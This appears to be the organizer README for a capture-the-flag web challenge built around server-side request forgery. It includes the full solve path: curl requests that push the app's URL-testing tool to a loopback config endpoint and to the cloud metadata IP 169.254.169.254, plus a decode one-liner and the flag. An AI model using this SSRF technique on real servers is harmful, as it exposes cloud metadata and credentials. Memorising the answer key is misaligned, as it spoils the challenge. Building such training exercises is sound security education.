# techcorp

Adapted from last year's real `internal_ssrf` challenge
(`techhunt_2025-main/internal_ssrf/challenge/legit_port_3001/index.js`),
now a SvelteKit + Tailwind app (see `../../DEPLOYMENT.md`), extended with
an XOR-encoded flag in the metadata response, so the vuln itself (SSRF)
gets you the data but a second, small decode step (malware/protocol
discipline) gets you the actual flag.

## Running it

```bash
npm install   # from challenges/ root, first time
npm run dev   # inside this directory
```

## Deployment note: needs a persistent process, not serverless

Uses `@sveltejs/adapter-node`, not `adapter-vercel`. The "internal
config" leak works by having the server fetch its own
`http://localhost:<port>/internal/config` — a real loopback HTTP call
that only resolves to anything on a host with an actual listening
process (Render, a VM). On a serverless platform there's no persistent
port for that self-request to reach. The metadata-endpoint part of the
exploit (the actual payoff) doesn't depend on this and would work either
way — it's pure code-level special-casing, not a real network call —
but keep this one off Vercel regardless, for the self-loopback step.

## Solve path (verified against the built adapter-node server)

1. `GET /sitemap.xml` lists `/dev-panel`, `changefreq: never` — not
   linked from the site's own nav.
2. `/dev-panel` has a "URL Testing Tool" that POSTs to `/api/test-url`.
   It blocklists anything that isn't a private/internal address — but
   the cloud-metadata IP (`169.254.169.254`) is explicitly allowed
   through, same as the real challenge it's adapted from.
3. Requesting `http://localhost:<port>/internal/config` through the tool
   leaks the XOR key used to obscure the metadata response's
   `customData` field.
4. Requesting `http://169.254.169.254/` returns metadata with
   `customData` set to a hex string — XOR it against the leaked key to
   get the flag.

```
$ curl -s -X POST http://localhost:3010/api/test-url -H "Content-Type: application/json" \
    -d '{"url":"http://localhost:3010/internal/config"}'
debug_cipher_key=techcorp-internal-debug-cipher
$ curl -s -X POST http://localhost:3010/api/test-url -H "Content-Type: application/json" \
    -d '{"url":"http://169.254.169.254/"}'
{"customData":"1209020f181c..."}
$ node -e "const h='1209020f...'; const k='techcorp-internal-debug-cipher';
    console.log(h.match(/.{2}/g).map((x,i)=>String.fromCharCode(parseInt(x,16)^k.charCodeAt(i%k.length))).join(''))"
flag{ssrf_t0_th3_m3tadata_s3rv1ce}
```

## TODO (organizer)

- [ ] Deploy to Render (or similar), update `site_url` in the hub's
      `content.ts`
- [ ] The sitemap's `<loc>` currently shows up as `https://` even over
      plain HTTP in local testing (`url.origin` under adapter-node
      without a real reverse proxy in front) — cosmetic only, resolves
      correctly once deployed behind Render's real TLS-terminating
      proxy; not worth chasing further locally
